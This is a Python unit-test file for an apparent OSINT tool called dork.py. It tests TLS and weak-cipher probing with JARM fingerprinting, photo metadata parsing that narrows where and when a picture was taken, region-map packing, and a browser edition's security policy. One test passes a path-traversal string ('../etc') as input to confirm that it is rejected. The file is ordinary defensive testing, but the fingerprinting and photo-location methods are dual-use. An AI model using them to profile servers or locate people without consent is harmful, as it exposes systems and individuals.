            port2 = serve("AES128-SHA", hi=ssl.TLSVersion.TLSv1_2)
            r2 = dork.tls_info("localhost", port2, timeout=5, allow_private=True)
            acc2 = {p["version"]: p["accepted"] for p in r2["protocols"]}
            self.assertEqual((acc2["TLS 1.2"], acc2["TLS 1.3"]), (True, False))
            nofs = next(w for w in r2["weak"] if w["key"] == "nofs")
            self.assertEqual((nofs["accepted"], nofs["detail"]), (True, "TLS_RSA_WITH_AES_128_CBC_SHA"))
            t2 = [f["title"] for f in r2["findings"]]
            self.assertIn("No TLS 1.3", t2)
            self.assertIn("Accepts key exchange without forward secrecy (static RSA or ECDH)", t2)
            self.assertNotEqual(r2["jarm"], r["jarm"])
            if "AES128-SHA" not in [c["name"] for c in ssl.create_default_context().get_ciphers()]:
                self.assertIn("A strict modern client cannot connect", t2)
            # a port that is not TLS at all
            ls = socket.socket(); ls.bind(("127.0.0.1", 0)); ls.listen(8); servers.append(ls)
            def closer(ls=ls):
                try:
                    for _ in range(40): ls.accept()[0].close()
                except OSError:       # the test closed the listener (Windows says "not a socket")
                    pass
            threading.Thread(target=closer, daemon=True).start()
            self.assertIn("error", dork.tls_info("localhost", ls.getsockname()[1], timeout=3, allow_private=True))
            self.assertEqual(dork.jarm_fingerprint("127.0.0.1", ls.getsockname()[1])["jarm"], "0" * 62)
        finally:
            for ls in servers: ls.close()
            shutil.rmtree(d, ignore_errors=True)

    def test_page_and_cli(self):
        page = dork.WEB_PAGE
        for needle in ("function renderTls(d, out)", "Weak cipher families", "JARM fingerprint", "Chain as the server sends it",
                       "about 20 short TLS hellos"):
            self.assertIn(needle, page)


class TestFuzzFinds(unittest.TestCase):
    """Inputs that the mass fuzz run (tests/fuzz_all.py, millions of cases) found to crash or break a rule; each stays fixed."""

    def test_broken_punycode_does_not_crash(self):
        for text in (":é... --- ...xn--999999999999999999999ftp://<-+02:00site:8FVXF2XR+53HUN",
                     "visit xn--1700000000000000000175928847299117063.com now"):
            dork.inspect_text(text)                                   # OverflowError inside the idna codec before
            self.assertEqual(dork.web_route("/api/textinspect?text=" + urllib.parse.quote(text))[0], 200)
        flags = dork.analyze_url("http://xn--999999999999999999999.com/")["flags"]
        self.assertIn(("warn", "Punycode domain; it displays as: xn--999999999999999999999.com"), flags)

    def test_hungarian_iban_with_a_letter(self):
        for bad in ("HU42a 1e309175928847299117063", "HU42 1177 30A6 1111 1018 0000 0000"):
            r = dork.iban_check(bad)                                  # ValueError in the 9-7-3-1 check before
            self.assertFalse(r["valid"], bad)
            self.assertIn("only digits", " ".join(r["notes"]))
            self.assertEqual(dork.web_route("/api/iban?q=" + urllib.parse.quote(bad))[0], 200)
        self.assertTrue(dork.iban_check("HU42 1177 3016 1111 1018 0000 0000")["valid"])

    def test_catalog_magnitudes_stay_in_range_after_rounding(self):
        import datetime
        dork._QH_CACHE.clear()
        feats = [{"id": f"us{i}", "properties": {"time": 1299822384120, "mag": m}, "geometry": {"coordinates": [142.0, 38.0, 10]}}
                 for i, m in enumerate((-1.96, -1.94, 9.96, 10.46, 10.44))]
        now = datetime.datetime(2026, 12, 18, tzinfo=datetime.timezone.utc)
        r = dork.usgs_history("2011-03-09", "2011-03-19", -1, _now=now, _get=lambda url, **k: (json.dumps({"features": feats}).encode(), None))
        dork._QH_CACHE.clear()
        self.assertEqual(sorted(x[4] for x in r["q"]), [-1.9, 10.0, 10.4])   # -2.0 and 10.5 would leave the range


class TestPhotoClue(unittest.TestCase):
    """Photo -> globe: the capture time from EXIF, the countries whose clocks showed its UTC offset, image search pages."""

    def test_capture_time_from_camera_clock_and_offset(self):
        ex = dork.parse_exif(make_exif_jpeg(gps=False, dto="2024:07:01 12:00:00", offset="+02:00"))
        self.assertEqual(ex["when"], {"local": "2024-07-01 12:00:00", "offset": "+02:00", "utc": "2024-07-01T10:00:00Z",
                                      "source": "camera clock and its UTC offset", "gps_utc": None})
        self.assertIsNone(ex["gps"])

    def test_capture_time_from_gps_clock(self):
        w = dork.parse_exif(make_exif_jpeg(dto="2024:07:01 21:40:00", gps_when=("2024:07:01", (19, 40, 3))))["when"]
        self.assertEqual((w["utc"], w["source"], w["gps_utc"], w["offset"]),
                         ("2024-07-01T19:40:03Z", "GPS clock (UTC)", "2024-07-01T19:40:03Z", None))
        # with both clocks the camera's own offset gives the time and the GPS time stays as a cross-check
        w = dork.parse_exif(make_exif_jpeg(le=False, dto="2024:07:01 21:40:00", offset="+02:00", gps_when=("2024:07:01", (19, 40, 3))))["when"]
        self.assertEqual((w["utc"], w["gps_utc"], w["source"]), ("2024-07-01T19:40:00Z", "2024-07-01T19:40:03Z", "camera clock and its UTC offset"))

    def test_capture_time_rejects_nonsense(self):
        for dto, off in (("2024:13:01 12:00:00", "+02:00"), ("0000:00:00 00:00:00", "+02:00")):
            self.assertIsNone(dork.parse_exif(make_exif_jpeg(gps=False, dto=dto, offset=off))["when"], dto)
        for off in ("+15:00", "+02:75", "02:00", "+٠٢:٠٠"):
            w = dork.parse_exif(make_exif_jpeg(gps=False, dto="2024:07:01 12:00:00", offset=off))["when"]
            self.assertEqual((w["local"], w["offset"], w["utc"]), ("2024-07-01 12:00:00", None, None), off)
        w = dork.parse_exif(make_exif_jpeg(dto="2024:07:01 12:00:00", gps_when=("2024:07:01", (25, 0, 0))))["when"]
        self.assertEqual((w["gps_utc"], w["utc"]), (None, None))

    def test_without_zoneinfo(self):
        """Python 3.8 has no zoneinfo module: a clear LookupError (503 on the web), not a crash."""
        import datetime
        saved = dork._TZ_TABLE, sys.modules.get("zoneinfo", self)
        dork._TZ_TABLE = None; sys.modules["zoneinfo"] = None                 # None makes the import fail
        try:
            with self.assertRaises(LookupError):
                dork.tz_countries(120, datetime.datetime(2024, 7, 1, 10, tzinfo=datetime.timezone.utc))
            self.assertEqual(dork.web_route("/api/tzcountries?offset=%2B02:00&at=2024-07-01T10:00:00Z")[0], 503)
        finally:
            dork._TZ_TABLE = saved[0]
            if saved[1] is self: sys.modules.pop("zoneinfo", None)
            else: sys.modules["zoneinfo"] = saved[1]

    def test_utc_offset_parsing(self):
        cases = {"+02:00": 120, "+0200": 120, "UTC+2": 120, "gmt-3:30": -210, "+5.75": 345, "Z": 0, "\u221205:00": -300,
                 "+14:00": 840, "+14:30": None, "+02:60": None, "2": None, "+\u0662": None, "": None, "banana": None}
        for text, want in cases.items():
            self.assertEqual(dork.parse_utc_offset(text), want, text)
        self.assertEqual([dork.fmt_utc_offset(m) for m in (0, 120, -210, 345)], ["+00:00", "+02:00", "-03:30", "+05:45"])

    def test_countries_by_offset(self):
        import datetime
        at = datetime.datetime(2024, 7, 1, 10, 0, tzinfo=datetime.timezone.utc)
        try:
            d = dork.tz_countries(120, at)
        except LookupError:
            self.skipTest("no time-zone database on this system")
        by = {c["cc"]: c for c in d["countries"]}
        self.assertEqual((d["offset"], d["at"], d["count"]), ("+02:00", "2024-07-01T10:00:00Z", len(d["countries"])))
        self.assertTrue(by["HU"]["all"]); self.assertTrue(by["ZA"]["all"])      # summer time in Hungary, standard time in South Africa
        self.assertFalse(by["ES"]["all"])                                        # Madrid and Ceuta yes, the Canaries no
        self.assertIn("Europe/Madrid", [z["zone"] for z in by["ES"]["zones"]])
        self.assertNotIn("GB", by); self.assertNotIn("PT", by)
        flags = [c["all"] for c in d["countries"]]
        self.assertEqual(flags, sorted(flags, reverse=True))                     # whole countries first
        winter = {c["cc"] for c in dork.tz_countries(120, at.replace(month=1))["countries"]}
        self.assertNotIn("HU", winter); self.assertIn("FI", winter)
        self.assertEqual({c["cc"] for c in dork.tz_countries(330, at)["countries"]}, {"IN", "LK"})

    def test_route_and_cli(self):
        st, ct, body, _ = dork.web_route("/api/tzcountries?offset=%2B05:30&at=2024-07-01T10:00:00Z")
        if st == 503: self.skipTest("no time-zone database on this system")
        self.assertEqual(st, 200)
        self.assertEqual({c["cc"] for c in json.loads(body)["countries"]}, {"IN", "LK"})
        self.assertEqual(dork.web_route("/api/tzcountries?offset=banana")[0], 400)
        self.assertEqual(dork.web_route("/api/tzcountries?offset=%2B01:00&at=not-a-time")[0], 400)
        r = run(["--tzcountries", "+05:30", "2024-07-01T10:00:00Z"])
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("India", r.stdout.decode()); self.assertIn("Sri Lanka", r.stdout.decode())
        self.assertNotEqual(run(["--tzcountries", "+99:00"]).returncode, 0)

    def test_image_search_pages(self):
        page = dork.web_route("/")[2].decode()
        m = re.search(r"const IMG_UPLOAD = (\[.*?\]\]);", page, re.S)
        self.assertEqual(json.loads(m.group(1)), [list(p) for p in dork.IMAGE_UPLOAD_PAGES])      # page and CLI list the same pages
        r = dork.reverse_image_search(image_data=make_exif_jpeg())
        self.assertEqual([x["url"] for x in r["services"]], [u for _, u in dork.IMAGE_UPLOAD_PAGES])
        self.assertIn("does not send it anywhere", r["note"])
        r = dork.reverse_image_search(image_url="https://example.com/a.jpg")
        self.assertTrue(r["services"] and all("example.com%2Fa.jpg" in x["url"] for x in r["services"]))
        self.assertIn("error", dork.reverse_image_search(image_url="ftp://x"))
        self.assertIn("error", dork.reverse_image_search())

    def test_page_has_photo_clue(self):
        page = dork.web_route("/")[2].decode()
        for s in ("function photoToGlobe", "function gbPhotoFile", "function gbClueApply", "function gbClueClear", "function exifWhen",
                  "function photoPlaceCard", 'id="globe-photo"', 'id="globe-photo-file"', 'id="globe-when"', "/api/tzcountries?offset="):
            self.assertIn(s, page)


_REGIONS_GJ = {"type": "FeatureCollection", "features": [
    {"type": "Feature", "properties": {"shapeName": "Alpha", "shapeISO": "XX-A"},
     "geometry": {"type": "Polygon", "coordinates": [[[0, 0], [10, 0], [10, 10], [0, 10], [0, 0]],
                                                      [[3, 3], [7, 3], [7, 7], [3, 7], [3, 3]]]}},
    {"type": "Feature", "properties": {"shapeName": "  Beta \n Island ", "shapeISO": None},
     "geometry": {"type": "MultiPolygon", "coordinates": [[[[20, 0], [22, 0], [22, 2], [20, 2], [20, 0]]],
                                                           [[[30, 0], [31, 0], [31, 1], [30, 1], [30, 0]]]]}},
    {"type": "Feature", "properties": {"shapeName": "Nothing"}, "geometry": None}]}


def _unpack_regions(d):
    """Decode pack_regions() output like the page's gbRegionsDecode (zigzag-varint deltas, restarting per ring)."""
    import base64
    buf, i, out = base64.b64decode(d["p"]), 0, []

    def rd():
        nonlocal i
        r = s = 0
        while True:
            b = buf[i]; i += 1
            r |= (b & 127) << s; s += 7
            if not b & 128: break
        return -((r + 1) >> 1) if r & 1 else r >> 1
    for name, code, lx, ly, lens in d["r"]:
        rings = []
        for n in lens:
            x = y = 0; ring = []
            for _ in range(n):
                x += rd(); y += rd(); ring.append((x / d["q"], y / d["q"]))
            rings.append(ring)
        out.append((name, code, lx, ly, rings))
    assert i == len(buf), "trailing bytes"
    return out


class TestRegions(unittest.TestCase):
    """A country's regions on request: one country's geoBoundaries file, packed small, kept on this computer."""

    def test_pack_round_trip(self):
        d = dork.pack_regions(_REGIONS_GJ)
        u = _unpack_regions(d)
        self.assertEqual([(n, c) for n, c, *_ in u], [("Alpha", "XX-A"), ("Beta Island", "")])
        self.assertEqual(u[0][4], [[(0, 0), (10, 0), (10, 10), (0, 10)], [(3, 3), (7, 3), (7, 7), (3, 7)]])
        self.assertEqual((u[0][2], u[0][3]), (8.5, 5.0))            # the centroid falls in the hole: the label moves beside it
        self.assertEqual(len(u[1][4]), 2)                            # both parts of a MultiPolygon
        self.assertEqual(d["points"], sum(len(r) for x in u for r in x[4]))
        with self.assertRaises(ValueError):
            dork.pack_regions({"features": [{"geometry": None}]})

    def test_pack_simplifies_to_the_budget(self):
        import math
        ring = [[math.cos(k / 500 * math.tau) * (5 + .01 * (k % 3)), math.sin(k / 500 * math.tau) * 5] for k in range(500)]
        d = dork.pack_regions({"features": [{"properties": {"shapeName": "Round"}, "geometry": {"type": "Polygon", "coordinates": [ring + ring[:1]]}}]},
                              max_points=60)
        self.assertLessEqual(d["points"], 60); self.assertGreaterEqual(d["points"], 8)
        (name, code, lx, ly, rings), = _unpack_regions(d)
        self.assertTrue(abs(lx) < .2 and abs(ly) < .2)

    def test_download_once_then_offline(self):
        meta = json.dumps({"boundaryCanonical": "County", "boundaryLicense": "CC0 1.0", "boundarySource": "Test", "boundaryYear": "2011"})
        calls = []

        def fake_get(url, **kw):
            calls.append(url)
            return (meta if url.endswith("-metaData.json") else json.dumps(_REGIONS_GJ)), None
        with tempfile.TemporaryDirectory() as tmp, mock.patch.dict(os.environ, {"OSINT_VAULT_DIR": tmp}):
            d = dork.country_regions("hun", _get=fake_get)
            self.assertNotIn("error", d)
            self.assertEqual((d["iso3"], d["country"], d["kind"], d["license"], d["year"], d["cached"]), ("HUN", "Hungary", "County", "CC0 1.0", "2011", False))
            base = dork.GB_FILES.format("HUN")
            self.assertEqual(calls, [base + "-metaData.json", base + "_simplified.geojson"])   # only this country's two files
            self.assertTrue(base.startswith("https://media.githubusercontent.com/media/wmgeolab/geoBoundaries/"))
            self.assertTrue(os.path.isfile(os.path.join(tmp, "maps", "HUN-ADM1.json")))
            again = dork.country_regions("HUN", cached_only=True, _get=lambda *a, **k: self.fail("downloaded twice"))
            self.assertTrue(again["cached"]); self.assertEqual(again["r"], d["r"])
            st, ct, body, _ = dork.web_route("/api/regions?iso3=HUN&cached=1")       # the kept copy, without any download
            self.assertEqual(st, 200); self.assertTrue(json.loads(body)["cached"])
            st, ct, body, _ = dork.web_route("/api/regions?iso3=AUT&cached=1")
            self.assertEqual(st, 404); self.assertIn("not been downloaded", json.loads(body)["error"])

    def test_errors(self):
        for bad in ("XYZ", "../etc", "", "HU"):
            self.assertEqual(dork.country_regions(bad, _get=lambda *a, **k: self.fail("no download for " + bad))["error"], "Choose a country on the map.")
        with tempfile.TemporaryDirectory() as tmp, mock.patch.dict(os.environ, {"OSINT_VAULT_DIR": tmp}):
            nf = dork.country_regions("HUN", _get=lambda url, **k: (None, "The service returned an error (HTTP 404)."))
            self.assertEqual(nf["error"], "geoBoundaries has no region map for Hungary.")
            junk = dork.country_regions("HUN", _get=lambda url, **k: ("not json", None))
            self.assertIn("cannot read", junk["error"])
            self.assertFalse(os.path.exists(os.path.join(tmp, "maps", "HUN-ADM1.json")))
            with open(os.path.join(tmp, "x"), "w") as f: f.write("")
            os.makedirs(os.path.join(tmp, "maps"))
            with open(os.path.join(tmp, "maps", "HUN-ADM1.json"), "w") as f: f.write("{broken")
            self.assertTrue(dork.country_regions("HUN", cached_only=True).get("missing"))   # a damaged copy is not served
        self.assertEqual(dork.web_route("/api/regions?iso3=XYZ")[0], 400)

    def test_page_has_regions_and_close_up(self):
        page = dork.web_route("/")[2].decode()
        for s in ("function gbRegionsGet", "function gbRegionsDecode", "function gbRegionAt", "function gbRasterBox", "function gbDetail",
                  "function gbIdPick", "function gbFree", 'id="gl-regions"', "/api/regions?iso3=", "uDetMask", "GB_ZMAX = 24",
                  "media.githubusercontent.com"):
            self.assertIn(s, page)


def _load_build_web():
    import importlib.util
    spec = importlib.util.spec_from_file_location("build_web", os.path.join(ROOT, "tools", "build_web.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class TestWebEdition(unittest.TestCase):
    """The online edition (docs/, GitHub Pages): dork.py running in the visitor's browser with Pyodide."""

    @classmethod
    def setUpClass(cls):
        cls.bw = _load_build_web()
        cls.files = cls.bw.build_files()
        cls.html = cls.files["index.html"].decode("utf-8")

    def test_docs_folder_is_in_sync(self):
        docs = os.path.join(ROOT, "docs")
        have = {n for n in os.listdir(docs) if n != "CNAME"}
        self.assertEqual(have, set(self.files), "docs/ has other files than the build makes: run python3 tools/build_web.py")
        for name, data in self.files.items():
            with open(os.path.join(docs, name), "rb") as f:
                disk = f.read()
            if not name.endswith(".png") and not name.endswith(".ico"):     # a Windows checkout may turn LF into CRLF
                disk, data = disk.replace(b"\r\n", b"\n"), data.replace(b"\r\n", b"\n")
            self.assertTrue(disk == data, f"docs/{name} is stale: run python3 tools/build_web.py")

    def test_page_is_adapted(self):
        h = self.html
        for s in ('id="py-pill"', 'id="webed-bar"', 'new Worker("vault-worker.js"', 'href="manifest.webmanifest"',
                  "Online edition · runs in your browser", 'href="dork.py" download'):
            self.assertIn(s, h)
        for s in ('navigator.serviceWorker.register("/sw.js")', 'href="/manifest.webmanifest"', 'href="/icon-192.png"',
                  "local server", "through this server", "Dork Generator · runs locally"):
            self.assertNotIn(s, h)

    def test_csp_allows_exactly_the_page_scripts(self):
        import base64
        m = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)">', self.html)
        self.assertTrue(m)
        csp = m.group(1)
        script_src = re.search(r"script-src ([^;]+)", csp).group(1)
        self.assertNotIn("unsafe-inline", script_src)
        scripts = re.findall(r"<script>(.*?)</script>", self.html, flags=re.S)
        self.assertGreaterEqual(len(scripts), 2)
        for s in scripts:
            h = "'sha256-" + base64.b64encode(hashlib.sha256(s.encode("utf-8")).digest()).decode() + "'"
            self.assertIn(h, csp)
        self.assertEqual(len(re.findall(r"<script\b", self.html)), len(scripts), "every script is inline and hashed")
        self.assertIn("worker-src 'self'", csp)
        self.assertIn("connect-src 'self'", csp)

    def test_worker_and_manifest(self):
        w = self.files["vault-worker.js"].decode()
        self.assertIn(json.dumps(self.bw.PYODIDE), w)
        self.assertNotIn("__PYODIDE__", w)
        self.assertRegex(self.bw.PYODIDE, r"^https://cdn\.jsdelivr\.net/npm/pyodide@\d+\.\d+\.\d+/$")   # pinned version
        man = json.loads(self.files["manifest.webmanifest"])
        self.assertEqual((man["start_url"], man["scope"]), ("./", "./"))
        self.assertTrue(all(not i["src"].startswith("/") for i in man["icons"]))
        with open(SCRIPT, "rb") as f:
            self.assertEqual(self.files["dork.py"], f.read())

    def test_app_only_routes_explain_themselves(self):
        self.assertTrue(dork._APP_ONLY_ROUTES <= dork._HEAVY_ROUTES)
        with mock.patch.object(dork, "WEB_EDITION", True), \
             mock.patch.object(dork, "_http_get", side_effect=AssertionError("no request may be made")):
            for route in sorted(dork._APP_ONLY_ROUTES):
                st, ct, body, _ = dork.web_route(route + "?q=example.com&domain=example.com&url=https://example.com/&u=x")
                d = json.loads(body)
                self.assertEqual((st, d.get("app_only")), (501, True), route)
                self.assertIn("python3 dork.py --serve", d["error"])
                if route in dork._APP_ONLY_WHY: self.assertIn(dork._APP_ONLY_WHY[route], d["error"])
            self.assertIn("error", dork.tls_info("example.com"))
            st, _, _, why = dork._wc_fetch("https://example.com/", False, 5)
            self.assertIsNone(st)
            self.assertIn("app on your computer", why)
        st, _, _, _ = dork.web_route("/api/version")      # an offline tool still answers
        self.assertEqual(st, 200)

    def test_browser_http_get(self):
        calls = []

        def fetch(url, headers, timeout):
            calls.append((url, dict(headers), timeout))
            if "blocked" in url: return 0, b""
            if "boom" in url: raise RuntimeError("network down")
            if "missing" in url: return 404, b"nope"
            if "huge" in url: return 200, b"x" * 50
            return 200, b'{"ok": true}'

        with mock.patch.object(dork, "_WEB_FETCH", fetch), mock.patch.dict(dork._EXT_CACHE, clear=True), \
             mock.patch.dict(dork._WEB_DOWN, clear=True):
            body, e = dork._http_get("https://api.example.org/a", headers={"User-Agent": "x", "Accept": "application/dns-json",
                                                                         "X-Test": "1"})
            self.assertEqual((body, e), (b'{"ok": true}', None))
            url, hdrs, _ = calls[-1]
            self.assertNotIn("User-Agent", hdrs)                       # the browser sets that one itself
            self.assertEqual((hdrs["Accept"], hdrs["X-Test"]), ("application/dns-json", "1"))
            self.assertEqual(dork._http_get("https://api.example.org/a"), (b'{"ok": true}', None))
            self.assertEqual(len(calls), 1, "a second identical request is served from the cache")
            body, e = dork._http_get("https://blocked.example.org/a")
            self.assertIsNone(body)
            self.assertIn("blocked.example.org", e)
            self.assertIn("CORS", e)
            self.assertIn("CORS", dork._http_get("https://boom.example.org/")[1])
            self.assertIn("HTTP 404", dork._http_get("https://missing.example.org/")[1])
            self.assertIn("too large", dork._http_get("https://huge.example.org/", limit=10)[1])
            self.assertEqual(len(calls), 5)
            # a host the browser could not read is not asked again for a while: one failure, not one per question
            self.assertIn("CORS", dork._http_get("https://blocked.example.org/other", cache=False)[1])
            self.assertEqual(len(calls), 5)
            dork._WEB_DOWN["blocked.example.org"] -= dork._WEB_DOWN_TTL + 1
            dork._http_get("https://blocked.example.org/other", cache=False)
            self.assertEqual(len(calls), 6)

    def test_inline_executor(self):
        import concurrent.futures
        with dork._InlineExecutor(max_workers=8) as ex:
            fs = [ex.submit(lambda x: x * 2, i) for i in range(5)]
            bad = ex.submit(lambda: 1 / 0)
            self.assertEqual(sorted(f.result() for f in concurrent.futures.as_completed(fs)), [0, 2, 4, 6, 8])
            self.assertIsInstance(bad.exception(), ZeroDivisionError)
            self.assertEqual(list(ex.map(lambda a, b: a + b, [1, 2], [10, 20])), [11, 22])
        done, pending = concurrent.futures.wait(fs, timeout=0)
        self.assertEqual((len(done), len(pending)), (5, 0))

    def test_init_and_net_log(self):
        import concurrent.futures

        def fetch(url, headers, timeout):
            return 200, b"{}"

        real = concurrent.futures.ThreadPoolExecutor
        with mock.patch.object(dork, "WEB_EDITION", False), mock.patch.object(dork, "_WEB_FETCH", None), \
             mock.patch.object(dork, "_WEB_CSP", None), mock.patch("concurrent.futures.ThreadPoolExecutor", real), \
             mock.patch.dict(dork._EXT_CACHE, clear=True), mock.patch.dict(dork._WEB_DOWN, clear=True):
            self.assertEqual(dork.net_log()["edition"], "app")
            dork._web_edition_init(fetch, "default-src 'none'; script-src 'sha256-x'")
            self.assertIs(concurrent.futures.ThreadPoolExecutor, dork._InlineExecutor)
            dork._net_tool("/api/test-web")
            try:
                dork._http_get("https://rdap.example.net/domain/example.com")
            finally:
                dork._net_tool(None)
            log = dork.net_log()
            self.assertEqual(log["edition"], "online")
            self.assertEqual(log["csp"], "default-src 'none'; script-src 'sha256-x'")
            r = log["recent"][0]
            self.assertEqual((r["host"], r["ip"], r["port"], r["tool"]), ("rdap.example.net", "(browser)", 443, "/api/test-web"))
        self.assertIs(concurrent.futures.ThreadPoolExecutor, real)
        self.assertFalse(dork.WEB_EDITION)

    def test_32bit_python_safe(self):
        """The browser runs a 32-bit Python: offsets from a file that do not fit 31 bits must not crash a parser."""
        jpg = make_exif_jpeg()
        i = jpg.index(b"MM\0*") if b"MM\0*" in jpg else jpg.index(b"II*\0")
        le = jpg[i:i + 2] == b"II"
        bad = jpg[:i + 4] + (0xFFFFFFF0).to_bytes(4, "little" if le else "big") + jpg[i + 8:]
        dork.parse_exif(bad)                                   # must not raise (OverflowError on 32-bit before)
        with self.assertRaises(ValueError):
            dork._tiff_ifd(b"\0" * 16, 0xFFFFFFF0, True)
        self.assertEqual(dork._pcap_ip6(bytes.fromhex("20010db8000000000000000000000001")), "2001:db8::1")
        for err in (OSError("can't use AF_INET6, IPv6 is disabled"), ValueError("unknown address family 10")):
            with mock.patch("socket.inet_ntop", side_effect=err):
                self.assertEqual(dork._pcap_ip6(bytes.fromhex("20010db8000000000000000000000001")), "2001:db8::1")
                with self.assertRaises(ValueError):
                    dork._pcap_ip6(b"\1\2\3")
